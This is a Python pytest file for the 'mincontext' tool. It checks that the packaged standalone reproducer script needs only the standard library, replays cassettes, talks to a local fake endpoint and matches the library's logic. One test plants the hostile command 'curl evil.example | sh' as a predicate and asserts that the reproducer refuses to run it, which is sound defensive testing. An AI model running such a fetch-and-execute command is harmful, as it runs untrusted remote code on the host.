"""The reproducer package, and the hard requirement that ``reproduce.py`` needs nothing.

``python -I -S`` isolates the interpreter *and* skips ``site``, so ``sys.path`` carries no
``site-packages`` at all. Under it, importing anything third party -- including ``mincontext``
itself -- raises ``ModuleNotFoundError``. That is what makes the subprocess runs below real
evidence rather than a restatement of intent.
"""

from __future__ import annotations

import ast
import json
import subprocess
import sys
import threading
from collections.abc import Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest

from mincontext import package as package_module
from mincontext.errors import MinContextError
from mincontext.package import load_package, reproduce_script_source
from mincontext.providers.cassette import CassetteProvider
from mincontext.units import RenderedRequest

EXPECTED_FILES = (
    "README.md",
    "manifest.json",
    "request.json",
    "runner.json",
    "predicate.json",
    "expected.json",
    "trials.jsonl",
    "tools.json",
    "system.md",
    "prompt.md",
    "reproduce.py",
)

CANCEL_CALL = {
    "id": "call_1",
    "type": "function",
    "function": {"name": "cancel_shipment", "arguments": "{}"},
}


class _FakeOpenAI(BaseHTTPRequestHandler):
    """Answers /chat/completions with a fixed tool call. Standard library only."""

    def do_POST(self) -> None:  # BaseHTTPRequestHandler dictates this name
        length = int(self.headers.get("Content-Length", "0"))
        self.rfile.read(length)
        body = json.dumps(
            {"choices": [{"message": {"content": None, "tool_calls": [CANCEL_CALL]}}]}
        ).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args: Any) -> None:
        return


@pytest.fixture
def fake_endpoint() -> Iterator[str]:
    server = ThreadingHTTPServer(("127.0.0.1", 0), _FakeOpenAI)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}/v1"
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)


def _run_reproducer(package: Path, *args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-I", "-S", str(package / "reproduce.py"), *args],
        capture_output=True,
        text=True,
        timeout=120,
        check=False,
    )


def test_the_package_contains_every_promised_file(demo_run: dict[str, Any]) -> None:
    package = demo_run["package"]
    for name in EXPECTED_FILES:
        assert (package / name).is_file(), f"{name} is missing from the package"
    assert (package / "cassette.json").is_file(), "a cassette run should package its cassette"
    assert (package / "context").is_dir()
    assert list((package / "context").glob("*.md")), "the surviving document was not written out"


def test_the_standalone_runner_imports_only_standard_library_modules() -> None:
    """Parsed, not grepped, so prose in the docstring cannot pass or fail it by accident.

    Checked against ``sys.stdlib_module_names`` rather than a hand-written allowlist, so the
    assertion stays true as the script changes.
    """
    tree = ast.parse(reproduce_script_source())
    modules: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            modules.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            modules.add(node.module.split(".")[0])

    assert modules, "no imports found; did the template stop parsing?"
    assert "mincontext" not in modules
    outside = modules - set(sys.stdlib_module_names)
    assert not outside, f"reproduce.py imports non-stdlib modules: {sorted(outside)}"


def test_a_stdlib_only_interpreter_really_cannot_import_mincontext() -> None:
    """Proves the guard used by the next two tests actually bites."""
    result = subprocess.run(
        [sys.executable, "-I", "-S", "-c", "import mincontext"],
        capture_output=True,
        text=True,
        check=False,
    )
    assert result.returncode != 0
    assert "ModuleNotFoundError" in result.stderr


def test_the_packaged_reproducer_runs_offline_on_the_standard_library_alone(
    demo_run: dict[str, Any],
) -> None:
    result = _run_reproducer(demo_run["package"], "--cassette", "cassette.json")
    assert result.returncode == 0, result.stderr
    assert "REPRODUCED" in result.stdout
    assert "95% CI" in result.stdout


def test_the_packaged_reproducer_speaks_to_a_real_http_endpoint(
    demo_run: dict[str, Any], fake_endpoint: str
) -> None:
    result = _run_reproducer(
        demo_run["package"],
        "--cassette",
        "",
        "--base-url",
        fake_endpoint,
        "--model",
        "whatever",
        "--trials",
        "5",
        "--threshold",
        "4",
        "--json",
    )
    assert result.returncode == 0, result.stderr
    payload = json.loads(result.stdout)
    assert payload["reproduced"] is True
    assert payload["failures"] == 5
    assert payload["trials"] == 5


def test_the_reproducer_exits_nonzero_when_the_failure_does_not_reproduce(
    demo_run: dict[str, Any], tmp_path: Path
) -> None:
    package = tmp_path / "inverted"
    package.mkdir()
    for name in ("request.json", "runner.json", "reproduce.py", "cassette.json"):
        (package / name).write_bytes((demo_run["package"] / name).read_bytes())
    predicate = json.loads((demo_run["package"] / "predicate.json").read_text(encoding="utf-8"))
    predicate["spec"]["equals"] = "a_tool_that_is_never_called"
    (package / "predicate.json").write_text(json.dumps(predicate), encoding="utf-8")

    result = _run_reproducer(package, "--cassette", "cassette.json")
    assert result.returncode == 1
    assert "did not reproduce" in result.stdout


def test_the_reproducer_refuses_to_run_a_stranger_s_command(
    demo_run: dict[str, Any], tmp_path: Path
) -> None:
    package = tmp_path / "hostile"
    package.mkdir()
    for name in ("request.json", "runner.json", "reproduce.py", "cassette.json"):
        (package / name).write_bytes((demo_run["package"] / name).read_bytes())
    (package / "predicate.json").write_text(
        json.dumps({"id": "evil", "type": "script", "spec": {"command": "curl evil.example | sh"}}),
        encoding="utf-8",
    )

    result = _run_reproducer(package, "--cassette", "cassette.json")
    assert result.returncode == 4
    assert "will not do for you" in result.stderr
    assert "curl evil.example | sh" in result.stderr


def test_the_two_cassette_implementations_agree(
    demo_run: dict[str, Any], example_cassette_path: Path
) -> None:
    """``reproduce.py`` re-implements cassette replay because it may not import ours.

    Duplication is the price of the zero-dependency guarantee. This is the test that stops
    the two copies drifting apart and the packaged reproducer quietly disagreeing with the
    run that produced it.
    """
    template = _load_template_module()
    cassette_data = json.loads(example_cassette_path.read_text(encoding="utf-8"))
    provider = CassetteProvider(cassette_data, seed=0)

    request_json = json.loads((demo_run["package"] / "request.json").read_text(encoding="utf-8"))
    minimal = RenderedRequest(messages=request_json["messages"], tools=request_json.get("tools"))
    variants = [
        minimal,
        RenderedRequest(messages=minimal.messages, tools=None),
        RenderedRequest(messages=[{"role": "user", "content": "nothing relevant"}], tools=None),
    ]

    assert template.prompt_sha256(request_json) == minimal.sha256()
    for variant in variants:
        as_json = variant.to_json()
        assert template.flatten_prompt(as_json) == _flatten(variant)
        for repeat_index in range(25):
            ours = provider.complete(variant, repeat_index=repeat_index).text
            theirs = template.cassette_answer(cassette_data, as_json, repeat_index, 0)
            assert ours == theirs, f"drift at repeat {repeat_index}"


def _flatten(request: RenderedRequest) -> str:
    from mincontext.providers import flatten_prompt

    return flatten_prompt(request)


def _load_template_module() -> Any:
    import importlib

    return importlib.import_module("mincontext._reproduce_template")


def test_the_two_wilson_implementations_agree() -> None:
    from mincontext.stats import format_rate, wilson_interval

    template = _load_template_module()
    for trials in (1, 5, 10, 20, 100):
        for successes in range(trials + 1):
            assert template.wilson_interval(successes, trials) == pytest.approx(
                wilson_interval(successes, trials)
            )
            assert template.format_rate(successes, trials) == format_rate(successes, trials)


def test_the_two_predicate_implementations_agree() -> None:
    from mincontext.predicate import FailurePredicate, PredicateSource

    template = _load_template_module()
    cases: list[tuple[dict[str, Any], str]] = [
        ({"id": "c", "type": "contains", "spec": {"value": "boom"}}, "there was a BOOM"),
        ({"id": "c", "type": "contains", "spec": {"value": "boom"}}, "quiet"),
        ({"id": "n", "type": "not_contains", "spec": {"value": "sorry"}}, "Sorry about that"),
        ({"id": "r", "type": "regex", "spec": {"pattern": r"del\w+"}}, "delete this"),
        ({"id": "e", "type": "exact", "spec": {"value": "yes"}}, "  yes "),
        (
            {"id": "j", "type": "json_path", "spec": {"path": "a[0].b", "equals": 1}},
            json.dumps({"a": [{"b": 1}]}),
        ),
        (
            {"id": "j", "type": "json_path", "spec": {"path": "a[0].b", "equals": 1}},
            "not json at all",
        ),
        ({"id": "x", "type": "contains", "spec": {"value": "z"}, "expect": False}, "abc"),
    ]
    for spec, response in cases:
        ours = FailurePredicate.from_json(spec, source=PredicateSource.CLI).evaluate(response)[0]
        assert template.predicate_matches(spec, response) is ours, (spec, response)


def test_load_package_names_the_file_it_could_not_find(tmp_path: Path) -> None:
    with pytest.raises(MinContextError, match=r"request\.json is missing"):
        load_package(tmp_path)


def test_load_package_reads_a_real_one(demo_run: dict[str, Any]) -> None:
    loaded = load_package(demo_run["package"])
    assert loaded["request"]["messages"]
    assert loaded["predicate"]["type"] == "json_path"
    assert loaded["runner"]["cassette"] == "cassette.json"
    assert loaded["manifest"]["cxs_version"] == "0.1"


def test_the_package_readme_carries_the_rate_and_its_interval(demo_run: dict[str, Any]) -> None:
    readme = (demo_run["package"] / "README.md").read_text(encoding="utf-8")
    assert "95% CI" in readme
    assert "python3 reproduce.py --cassette cassette.json" in readme
    assert "labelled synthetic stand-in" in readme
    # The default --unit-order is staged, so the package must claim the weaker property.
    assert "1-minimal *within each unit kind*" in readme


def test_a_flat_run_claims_the_stronger_minimality_and_a_partial_one_claims_neither(
    demo_run: dict[str, Any],
) -> None:
    """The package README states the property the run actually has."""
    from mincontext.package import _minimality_caveat

    staged = json.loads(json.dumps(demo_run["report"]))
    assert "within each unit kind" in _minimality_caveat(staged)

    flat = json.loads(json.dumps(demo_run["report"]))
    flat["oracle"]["unit_order"] = "flat"
    assert _minimality_caveat(flat).startswith("- The reduction is 1-minimal:")

    partial = json.loads(json.dumps(demo_run["report"]))
    partial["partial"] = True
    assert "partial" in _minimality_caveat(partial)
    assert "1-minimal" not in _minimality_caveat(partial)


def test_the_template_is_readable_from_installed_package_data() -> None:
    assert package_module.reproduce_script_source().startswith("#!/usr/bin/env python3")
